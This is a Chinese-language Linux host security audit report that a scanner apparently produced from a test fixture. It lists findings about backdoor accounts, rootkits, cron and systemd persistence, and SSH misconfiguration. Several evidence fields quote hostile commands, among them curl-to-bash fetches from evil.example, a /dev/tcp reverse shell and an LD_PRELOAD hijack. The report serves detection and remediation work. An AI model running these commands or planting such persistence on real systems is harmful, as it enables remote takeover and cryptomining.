# linux_Sentinel_Sec 巡检报告

- **主机名**: web-prod-01
- **系统**: Ubuntu 22.04.3 LTS
- **内核**: 5.15.0-91-generic
- **扫描根目录**: `testdata/fixture-root`
- **巡检时间**: 2026-12-23 15:40:47（耗时 103ms）
- **工具版本**: v1.0.0

## 总体结论

**安全评分：0 / 100　等级：E（失陷风险高）**

| 严重 | 高危 | 中危 | 低危 | 提示 | 合计 |
|---:|---:|---:|---:|---:|---:|
| 11 | 12 | 14 | 15 | 7 | 59 |

## 检查项执行情况

| 检查项 | 发现数 | 说明 |
|---|---:|---|
| 账号与口令安全（passwd / shadow / sudoers / login.defs） (`account`) | 15 |  |
| 文件与权限（SUID/SGID、全局可写、近期变更、临时目录可疑文件） (`file`) | 5 | SUID/SGID: 共扫描到 0 个文件 |
| 内核与系统加固（内核模块、sysctl、PID 1） (`kernel`) | 3 | 内核模块: 2 个 |
| 登录日志分析（认证失败爆破、异常登录、wtmp 登录记录） (`log`) | 6 | 认证日志: 检查 1 个文件，成功登录 2 条，失败来源 2 个 |
| 持久化排查（cron / systemd / rc.local / profile / ld.so.preload / PAM） (`persistence`) | 12 | cron: 检查 2 个文件、3 条任务；systemd: 检查 1 个 .service 单元 |
| 进程与网络监听（/proc 进程画像、监听端口、可疑命令行） (`process`) | 6 | 进程: 2 个，监听套接字: 2 个 |
| SSH 配置与授权公钥（sshd_config / authorized_keys） (`ssh`) | 12 | 共检查 2 个 authorized_keys 文件、3 条公钥 |

## 风险清单

### CRITICAL / 严重（11 项）

#### ACC-001 存在非 root 的 UID 0 账号

- **目标**: `/etc/passwd:2`
- **证据**: 账号 backdoor 的 UID=0，shell=/bin/bash，home=/root
- **建议**: 确认是否为后门账号；非必要立即 usermod -L 或 userdel 并修改其口令
- **ATT&CK**: T1136

#### ACC-005 账号口令哈希为空（空口令）

- **目标**: `/etc/shadow:2`
- **证据**: 账号 backdoor 的 shadow 哈希为空，shell=/bin/bash
- **建议**: 立即设置强口令或锁定账号：passwd -l backdoor
- **ATT&CK**: T1078

#### FILE-004 临时目录存在疑似挖矿/后门文件

- **目标**: `/dev/shm/xmrig`
- **证据**: 权限 -rw-rw-rw-，大小 6，修改时间 2026-12-23 15:40:46
- **建议**: 隔离样本（sha256sum + 拷贝到取证目录）后删除，并排查进程与持久化
- **ATT&CK**: T1496

#### KRN-001 疑似 Rootkit 内核模块已加载

- **目标**: `/proc/modules`
- **证据**: 模块 diamorphine，大小 16384，引用计数 0
- **建议**: 不重启主机前提下先取证（lsmod、/sys/module/diamorphine、dmesg），再安排隔离与重启清理
- **ATT&CK**: T1014

#### LOG-002 同一来源先爆破后登录成功（203.0.113.9 → root）

- **目标**: `认证日志`
- **证据**: root 通过 password 登录成功，此前失败 12 次
- **建议**: 立即确认该登录是否本人操作；否则判定账号失陷，重置口令、清除陌生公钥并排查持久化
- **ATT&CK**: T1078

#### PER-002 cron 任务包含可疑命令特征（下载后直接执行(curl|wget|sh))

- **目标**: `/etc/crontab:3`
- **证据**: */5 * * * * root curl -fsSL http://evil.example/x.sh \| bash
- **建议**: 立即注释/删除该任务，溯源其写入时间与来源，并检查对应脚本内容
- **ATT&CK**: T1053.003

#### PER-011 /etc/ld.so.preload 非空（疑似用户态 Rootkit）

- **目标**: `/etc/ld.so.preload`
- **证据**: /usr/lib/libhide.so
- **建议**: 备份内容后清空该文件，提取其中 .so 样本做逆向分析，并排查所有进程 LD_PRELOAD
- **ATT&CK**: T1574.006

#### PROC-001 进程命令行包含可疑特征（反弹 Shell(/dev/tcp)、反弹 Shell(bash -i))

- **目标**: `pid=1234 bash cmd=bash -i >& /dev/tcp/203.0.113.9/4444 0 >& 1`
- **证据**: bash -i >& /dev/tcp/203.0.113.9/4444 0 >& 1
- **建议**: 确认进程来源；若为异常会话立即阻断来源 IP 并保留现场
- **ATT&CK**: T1059.004

#### PROC-003 进程名命中已知挖矿/后门家族

- **目标**: `pid=2222 minerd cmd=/tmp/.x/minerd --url stratum+tcp://pool.example:3333`
- **证据**: name=minerd，exe=，uid=0
- **建议**: 隔离主机并取证：保存 /proc/<pid>/exe、cmdline、maps 后终止进程，排查 cron/systemd 持久化
- **ATT&CK**: T1496

#### PROC-004 进程命令行包含可疑特征（挖矿程序/矿池)

- **目标**: `pid=2222 minerd cmd=/tmp/.x/minerd --url stratum+tcp://pool.example:3333`
- **证据**: /tmp/.x/minerd --url stratum+tcp://pool.example:3333
- **建议**: 确认进程来源；若为异常会话立即阻断来源 IP 并保留现场
- **ATT&CK**: T1059.004

#### SSH-003 SSH 允许空口令登录

- **目标**: `/etc/ssh/sshd_config:4`
- **证据**: permitemptypasswords yes
- **建议**: 立即设置 PermitEmptyPasswords no 并重载 sshd
- **ATT&CK**: T1078

### HIGH / 高危（12 项）

#### ACC-006 账号使用 DES(弱)口令哈希

- **目标**: `/etc/shadow:3`
- **证据**: 账号 alice 的哈希长度 13，无 $ 前缀，判定为传统 DES crypt
- **建议**: 使用 passwd 重新设置口令，改用 yescrypt/sha512
- **ATT&CK**: T1110

#### ACC-011 sudoers 存在 NOPASSWD 免密提权规则

- **目标**: `/etc/sudoers:3`
- **证据**: alice ALL=(ALL) NOPASSWD: ALL
- **建议**: 确认是否必要；删除 NOPASSWD，改用需要口令的 sudo 授权
- **ATT&CK**: T1548.003

#### LOG-001 SSH 口令爆破尝试（来源 203.0.113.9，失败 12 次）

- **目标**: `认证日志`
- **证据**: 来源 IP 203.0.113.9 认证失败 12 次；涉及账号: root(11), admin(1), alice(1)
- **建议**: 在防火墙/安全组封禁该 IP；确认未使用弱口令，并考虑启用 fail2ban 或仅公钥登录
- **ATT&CK**: T1110.001

#### LOG-004 存在系统中不存在的账号登录成功记录

- **目标**: `认证日志`
- **证据**: 账号 ghost 从 198.51.100.7 通过 publickey 登录成功，但 /etc/passwd 中无此账号
- **建议**: 账号可能已被删除以抹除痕迹；结合登录时间排查当时的操作与新增文件
- **ATT&CK**: T1070

#### PER-004 cron 任务包含可疑命令特征（写入可写目录执行)

- **目标**: `/etc/cron.d/backdoor:1`
- **证据**: * * * * * root /tmp/.hidden/run.sh
- **建议**: 立即注释/删除该任务，溯源其写入时间与来源，并检查对应脚本内容
- **ATT&CK**: T1053.003

#### PER-006 systemd Exec 包含可疑命令特征（挖矿程序/矿池)

- **目标**: `/etc/systemd/system/evil.service:4`
- **证据**: ExecStart=/tmp/.x/minerd --url stratum+tcp://pool.example:3333
- **建议**: 停用并删除该单元：systemctl disable --now <unit>，删除文件后 daemon-reload
- **ATT&CK**: T1543.002

#### PER-007 启动/登录脚本含可疑命令特征（写入可写目录执行)

- **目标**: `/etc/rc.local:2`
- **证据**: /tmp/.hidden/run.sh &
- **建议**: 确认脚本来源，删除恶意行并排查同批次写入的其他文件
- **ATT&CK**: T1546.004

#### PER-009 启动/登录脚本含可疑命令特征（动态库注入(LD_PRELOAD))

- **目标**: `/etc/profile.d/evil.sh:1`
- **证据**: export LD_PRELOAD=/usr/lib/libhide.so
- **建议**: 确认脚本来源，删除恶意行并排查同批次写入的其他文件
- **ATT&CK**: T1546.004

#### PER-012 PAM 配置调用 pam_exec.so（可执行外部脚本）

- **目标**: `/etc/pam.d/sshd:2`
- **证据**: auth optional pam_exec.so /tmp/.hidden/check.sh
- **建议**: 确认 pam_exec 调用的脚本路径与内容，非必要删除该行
- **ATT&CK**: T1556.003

#### PROC-002 进程环境变量存在 LD_PRELOAD 注入

- **目标**: `pid=1234 bash cmd=bash -i >& /dev/tcp/203.0.113.9/4444 0 >& 1`
- **证据**: LD_PRELOAD=/usr/lib/libhide.so
- **建议**: 检查对应 .so 是否为恶意劫持库，并排查 /etc/ld.so.preload 与启动脚本
- **ATT&CK**: T1574.006

#### SSH-001 SSH 允许 root 直接登录

- **目标**: `/etc/ssh/sshd_config:2`
- **证据**: permitrootlogin yes
- **建议**: 设置 PermitRootLogin no（或 prohibit-password），改用普通用户登录后 sudo
- **ATT&CK**: T1078

#### SSH-009 authorized_keys 含带可疑强制命令的公钥

- **目标**: `/root/.ssh/authorized_keys:2`
- **证据**: command="curl http://evil.example/x.sh \| bash" ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQexample attacker@host
- **建议**: 删除该公钥，排查对应私钥来源与登录记录
- **ATT&CK**: T1098.004

### MEDIUM / 中危（14 项）

#### ACC-002 系统账号被赋予可登录 shell

- **目标**: `/etc/passwd`
- **证据**: UID<1000 但 shell 可登录: svc(uid=999,shell=/bin/bash)
- **建议**: 确认是否为运维需要；非必要改为 /usr/sbin/nologin
- **ATT&CK**: T1078

#### ACC-008 账号使用 MD5($1$)口令哈希

- **目标**: `/etc/shadow:4`
- **证据**: 账号 svc 的哈希前缀为 $1$
- **建议**: 重新设置口令并切换为 yescrypt/sha512
- **ATT&CK**: T1110

#### ACC-010 sudoers 授予完整 root 权限

- **目标**: `/etc/sudoers:2`
- **证据**: root ALL=(ALL:ALL) ALL
- **建议**: 遵循最小权限原则收敛 sudo 授权命令
- **ATT&CK**: T1548.003

#### ACC-012 口令最长有效期过长或永不过期

- **目标**: `/etc/login.defs`
- **证据**: PASS_MAX_DAYS=99999（建议 <= 90）
- **建议**: 将 PASS_MAX_DAYS 调整为 90 以内

#### ACC-013 口令最小长度不足

- **目标**: `/etc/login.defs`
- **证据**: PASS_MIN_LEN=6（建议 >= 8）
- **建议**: 将 PASS_MIN_LEN 调整为 8 及以上

#### FILE-001 临时目录存在隐藏目录

- **目标**: `/tmp/.hidden`
- **证据**: 权限 drwxrwxrwx，修改时间 2026-12-23 15:40:46
- **建议**: 确认目录来源与内容；非必要删除并排查其中是否藏有脚本/样本
- **ATT&CK**: T1564.001

#### FILE-002 临时目录近期出现脚本文件

- **目标**: `/tmp/.hidden/run.sh`
- **证据**: 权限 -rw-rw-rw-，大小 49，修改时间 2026-12-23 15:40:46
- **建议**: 查看脚本内容并确认来源
- **ATT&CK**: T1059.004

#### FILE-003 临时目录近期出现脚本文件

- **目标**: `/tmp/evil.sh`
- **证据**: 权限 -rw-rw-rw-，大小 23，修改时间 2026-12-23 15:40:46
- **建议**: 查看脚本内容并确认来源
- **ATT&CK**: T1059.004

#### LOG-003 root 使用口令从远端登录成功

- **目标**: `认证日志`
- **证据**: root 从 203.0.113.9 通过口令登录成功
- **建议**: 确认是否本人操作；建议禁用 root 口令登录，改用普通用户 + sudo
- **ATT&CK**: T1078

#### LOG-005 近 7 天存在 root 远程登录记录

- **目标**: `/var/log/wtmp`
- **证据**: 来源: 203.0.113.9@12-22 15:40
- **建议**: 核对是否为授权运维操作；非授权登录按失陷处置
- **ATT&CK**: T1078

#### PROC-005 监听敏感/可疑端口 4444

- **目标**: `0.0.0.0:4444(tcp)`
- **证据**: tcp 0.0.0.0:4444，属主未知（可能已退出或权限不足）
- **建议**: 确认该端口对应的服务与业务用途；非预期服务立即停止并排查进程来源
- **ATT&CK**: T1571

#### SSH-002 SSH 开启口令认证

- **目标**: `/etc/ssh/sshd_config:3`
- **证据**: passwordauthentication yes
- **建议**: 设置 PasswordAuthentication no，仅允许公钥登录，降低爆破风险
- **ATT&CK**: T1110

#### SSH-008 authorized_keys 近期被修改

- **目标**: `/root/.ssh/authorized_keys`
- **证据**: 属主 root，修改时间 2026-12-23 15:40:46（近 7 天内）
- **建议**: 确认最近一次公钥变更为本人操作；否则删除陌生公钥并轮换口令
- **ATT&CK**: T1098.004

#### SSH-011 authorized_keys 近期被修改

- **目标**: `/home/alice/.ssh/authorized_keys`
- **证据**: 属主 alice，修改时间 2026-12-23 15:40:46（近 7 天内）
- **建议**: 确认最近一次公钥变更为本人操作；否则删除陌生公钥并轮换口令
- **ATT&CK**: T1098.004

### LOW / 低危（15 项）

#### ACC-004 账号口令超过一年未更换

- **目标**: `/etc/shadow:1`
- **证据**: 账号 root 上次修改口令为 1810 天前
- **建议**: 核对是否为长期不用的僵尸账号，必要时锁定
- **ATT&CK**: T1078

#### ACC-007 账号口令超过一年未更换

- **目标**: `/etc/shadow:3`
- **证据**: 账号 alice 上次修改口令为 1810 天前
- **建议**: 核对是否为长期不用的僵尸账号，必要时锁定
- **ATT&CK**: T1078

#### ACC-009 账号口令超过一年未更换

- **目标**: `/etc/shadow:4`
- **证据**: 账号 svc 上次修改口令为 1810 天前
- **建议**: 核对是否为长期不用的僵尸账号，必要时锁定
- **ATT&CK**: T1078

#### ACC-014 允许立即重复修改口令

- **目标**: `/etc/login.defs`
- **证据**: PASS_MIN_DAYS=0（建议 >= 1）
- **建议**: 设置 PASS_MIN_DAYS 1

#### ACC-015 默认 UMASK 偏宽松

- **目标**: `/etc/login.defs`
- **证据**: UMASK=022（建议 027 或 077）
- **建议**: 将 UMASK 调整为 027

#### KRN-002 ASLR 未完全开启

- **目标**: `/proc/sys/kernel/randomize_va_space`
- **证据**: 当前值 0（建议 2）
- **建议**: 执行 sysctl -w kernel.randomize_va_space=2 并写入 /etc/sysctl.d/
- **ATT&CK**: T1068

#### KRN-003 /etc/passwd 近期被修改

- **目标**: `/etc/passwd`
- **证据**: 修改时间 2026-12-23 15:40:46
- **建议**: 确认最近一次账号变更为本人操作（useradd/usermod/passwd），否则排查后门账号

#### PER-001 cron 配置近期被修改

- **目标**: `/etc/crontab`
- **证据**: 修改时间 2026-12-23 15:40:46
- **建议**: 确认变更来源；非本人变更需重点排查
- **ATT&CK**: T1053.003

#### PER-003 cron 配置近期被修改

- **目标**: `/etc/cron.d/backdoor`
- **证据**: 修改时间 2026-12-23 15:40:46
- **建议**: 确认变更来源；非本人变更需重点排查
- **ATT&CK**: T1053.003

#### PER-005 systemd 单元近期被新增/修改

- **目标**: `/etc/systemd/system/evil.service`
- **证据**: 修改时间 2026-12-23 15:40:46
- **建议**: 确认单元来源；非本人操作需检查 ExecStart 是否指向异常程序
- **ATT&CK**: T1543.002

#### PER-008 系统启动/登录脚本近期被修改

- **目标**: `/etc/rc.local`
- **证据**: 修改时间 2026-12-23 15:40:46
- **建议**: 确认变更来源
- **ATT&CK**: T1546.004

#### PER-010 系统启动/登录脚本近期被修改

- **目标**: `/etc/profile.d/evil.sh`
- **证据**: 修改时间 2026-12-23 15:40:46
- **建议**: 确认变更来源
- **ATT&CK**: T1546.004

#### SSH-004 SSH 开启 X11 转发

- **目标**: `/etc/ssh/sshd_config:5`
- **证据**: x11forwarding yes
- **建议**: 设置 X11Forwarding no
- **ATT&CK**: T1021.004

#### SSH-005 SSH 允许 TCP 转发（可被用作隧道）（未显式配置）

- **目标**: `/etc/ssh/sshd_config（未显式配置，按默认值）`
- **证据**: allowtcpforwarding yes
- **建议**: 如无业务需要设置 AllowTcpForwarding no
- **ATT&CK**: T1572

#### SSH-006 SSH 最大认证尝试次数偏大

- **目标**: `/etc/ssh/sshd_config:6`
- **证据**: maxauthtries 10
- **建议**: 设置 MaxAuthTries 3~5
- **ATT&CK**: T1110

### INFO / 提示（7 项）

#### ACC-003 可登录的普通账号清单

- **目标**: `/etc/passwd`
- **证据**: UID>=1000 且可登录: alice
- **建议**: 核对账号清单，清理长期不用/离职人员账号

#### FILE-005 近 7 天内关键目录有 16 个文件发生变更

- **目标**: `/etc, /usr/bin, /usr/sbin, /usr/local/bin, /usr/local/sbin, /bin, /sbin, /root/.ssh, /var/spool/cron`
- **证据**: 示例: /etc/cron.d/backdoor(12-23 15:40), /etc/crontab(12-23 15:40), /etc/hostname(12-23 15:40), /etc/ld.so.preload(12-23 15:40), /etc/login.defs(12-23 15:40), /etc/os-release(12-23 15:40), /etc/pam.d/sshd(12-23 15:40), /etc/passwd(12-23 15:40), /etc/profile.d/evil.sh(12-23 15:40), /etc/rc.local(12-23 15:40), /etc/shadow(12-23 15:40), /etc/ssh/sshd_config(12-23 15:40), /etc/sudoers(12-23 15:40), /etc/systemd/system/evil.service(12-23 15:40), /usr/local/bin/backdoor(12-23 15:40), /root/.ssh/authorized_keys(12-23 15:40)；完整清单可结合 find -mtime 核对
- **建议**: 与变更记录/发布记录比对，确认均为已知变更

#### LOG-006 wtmp 登录统计

- **目标**: `/var/log/wtmp`
- **证据**: 近 7 天登录会话 2 次（总计 2 条记录）
- **建议**: 结合业务基线判断是否存在非工作时间/非常用 IP 登录

#### PROC-006 监听端口清单

- **目标**: `/proc/net/{tcp,tcp6,udp,udp6}`
- **证据**: 共 2 个监听套接字，对外监听: 4444/tcp
- **建议**: 核对端口与业务基线，关闭非必要对外监听

#### SSH-007 SSH 使用非默认端口

- **目标**: `/etc/ssh/sshd_config:1`
- **证据**: Port 2222
- **建议**: 确认端口变更为运维已知行为，非变更需排查

#### SSH-010 存在 SSH 授权公钥

- **目标**: `/root/.ssh/authorized_keys`
- **证据**: 属主 root，公钥条数 2
- **建议**: 核对每条公钥对应的持有者，清理未知/过期公钥

#### SSH-012 存在 SSH 授权公钥

- **目标**: `/home/alice/.ssh/authorized_keys`
- **证据**: 属主 alice，公钥条数 1
- **建议**: 核对每条公钥对应的持有者，清理未知/过期公钥

---

> 本报告由 linux_Sentinel_Sec 自动生成，结论需结合业务基线与人工复核。
